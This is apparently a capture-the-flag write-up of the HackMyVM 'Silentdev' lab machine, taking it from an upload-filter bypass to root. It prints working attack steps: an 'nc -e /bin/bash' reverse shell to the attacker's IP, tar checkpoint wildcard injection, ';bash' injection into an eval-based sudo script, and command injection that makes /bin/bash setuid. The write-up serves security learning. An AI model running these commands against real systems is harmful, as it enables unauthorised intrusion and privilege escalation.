---
date: 2025-09-10T15:07:23+08:00
title : 'HackMyVM-Slientdev'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.183 --min-rate 5000 -oN ~/nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-09-10 03:07 EDT
Nmap scan report for silentdev (192.168.31.183)
Host is up (0.00028s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:2C:D0:4F (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.48 seconds
$ gobuster dir -u http://192.168.31.183/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html

/index.html           (Status: 200) [Size: 1602]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.31.183/uploads/]
/upload.php           (Status: 200) [Size: 29]
/server-status        (Status: 403) [Size: 279]
```

![截图 1](assets/001.png)

找了一下隐写没找到

![截图 2](assets/002.png)

修改一下 Content-Type 成功绕过

```text
(remote) www-data@silentdev:/var/www/html/uploads$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(developers)
```

弹回 shell

```text
(remote) www-data@silentdev:/var/www/html/uploads$ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/bash
alfonso:x:1000:1000:,,,:/home/alfonso:/bin/bash
developer:x:1002:1003::/home/developer:/bin/sh
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin

(remote) www-data@silentdev:/var/www/html/uploads$ find / -group developer 2>/dev/null
/home/developer
/home/developer/.bashrc
/home/developer/.profile
/home/developer/.bash_logout
/var/backups/project.tgz

(remote) www-data@silentdev:/var/www/html/uploads$ ls -la /var/backups/project.tgz
-rw-r--r-- 1 developer developer 1049 Sep 10 08:32 /var/backups/project.tgz
```

下载下来看一下 跟 /var/www/ 下的东西一模一样

看一眼定时任务

```text
2025/09/10 08:45:01 CMD: UID=1002  PID=1185   | /bin/sh -c cd /opt/project && tar -zcf /var/backups/project.tgz *
2025/09/10 08:45:01 CMD: UID=1002  PID=1186   | tar -zcf /var/backups/project.tgz index.html
2025/09/10 08:45:01 CMD: UID=1002  PID=1187   | /bin/sh -c gzip
```

这就很简单了 一个很标准的 tar 提权

```text
(remote) www-data@silentdev:/opt/project$ touch -- '--checkpoint=1'
(remote) www-data@silentdev:/opt/project$ touch -- '--checkpoint-action=exec=sh exp.sh'
(remote) www-data@silentdev:/opt/project$ nano exp.sh
Unable to create directory /var/www/.local/share/nano/: No such file or directory
It is required for saving/loading search history or cursor positions.

exp.sh

#!/bin/sh
nc -e /bin/bash 192.168.31.187 6666

(remote) www-data@silentdev:/opt/project$ chmod +x exp.sh
```

弹回 shell

```text
(remote) developer@silentdev:/opt/project$ id
uid=1002(developer) gid=1003(developer) groups=1003(developer),1004(developers)

(remote) developer@silentdev:/opt/project$ sudo -l
Matching Defaults entries for developer on silentdev:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User developer may run the following commands on silentdev:
    (alfonso) NOPASSWD: /usr/bin/sysinfo.sh
(remote) developer@silentdev:/opt/project$ cat /usr/bin/sysinfo.sh
#!/bin/bash

echo "Hello $USER, checking system status."

echo "Choose an option:"
echo "1. Disk usage (df)"
echo "2. Running processes (ps)"
echo "3. Exit"

read -p "Enter option (1-3): " opt

case "$opt" in
        1) action="df" ;;
        2) action="ps" ;;
        3) echo "Goodbye!"; exit ;;
        *) action="echo Invalid option" ;;
esac

read -p "Any additional options?: " extra

eval "$action $extra"
```

这个拼接太简单了 我都看出来了 直接拼接上去

```text
(remote) developer@silentdev:/home/developer$ sudo -u alfonso /usr/bin/sysinfo.sh
Hello alfonso, checking system status.
Choose an option:
1. Disk usage (df)
2. Running processes (ps)
3. Exit
Enter option (1-3): 1
Any additional options?: ;bash
Filesystem     1K-blocks    Used Available Use% Mounted on
udev              983480       0    983480   0% /dev
tmpfs             201452     524    200928   1% /run
/dev/sda1        6148656 1875588   3939756  33% /
tmpfs            1007244       0   1007244   0% /dev/shm
tmpfs               5120       0      5120   0% /run/lock

(remote) alfonso@silentdev:/home/alfonso$ id
uid=1000(alfonso) gid=1000(alfonso) groups=1000(alfonso),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev)

(remote) alfonso@silentdev:/home/alfonso$ cat user.txt
flag{A89aHFj3830878y3hFJ3h2oH}

(remote) alfonso@silentdev:/home/alfonso$ sudo -l
Matching Defaults entries for alfonso on silentdev:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User alfonso may run the following commands on silentdev:
    (ALL) NOPASSWD: /usr/bin/silentgets
(remote) alfonso@silentdev:/home/alfonso$ ls -la /usr/bin/silentgets
-rwxr-xr-x 1 root root 740928 Apr 19 15:27 /usr/bin/silentgets
(remote) alfonso@silentdev:/home/alfonso$ file /usr/bin/silentgets
/usr/bin/silentgets: ELF 32-bit LSB executable, Intel 80386, version 1 (GNU/Linux), statically linked, BuildID[sha1]=faab9c84241c2cd5503077cc1bda8f05e0c81930, for GNU/Linux 3.2.0, with debug_info, not stripped
```

拿下来看一下

![截图 3](assets/003.png)

![截图 4](assets/004.png)

读取一行的输入，插入到 %s 的地方，然后去执行这个命令

可以命令注入

```text
(remote) alfonso@silentdev:/home/alfonso$ sudo /usr/bin/silentgets
Enter the username: root /etc/passwd ;chmod +s /bin/bash; cat
root:x:0:0:root:/root:/bin/bash
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:107::/nonexistent:/usr/sbin/nologin
alfonso:x:1000:1000:,,,:/home/alfonso:/bin/bash
developer:x:1002:1003::/home/developer:/bin/sh
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin

(remote) alfonso@silentdev:/home/alfonso$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1265648 Mar 29  2024 /bin/bash

(remote) alfonso@silentdev:/home/alfonso$ bash -p
(remote) root@silentdev:/home/alfonso# id
uid=1000(alfonso) gid=1000(alfonso) euid=0(root) egid=0(root) groups=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),1000(alfonso)

(remote) root@silentdev:/root# cat root.txt
flag{p7609TNt6a0bGF8HW78BG7eh}
```
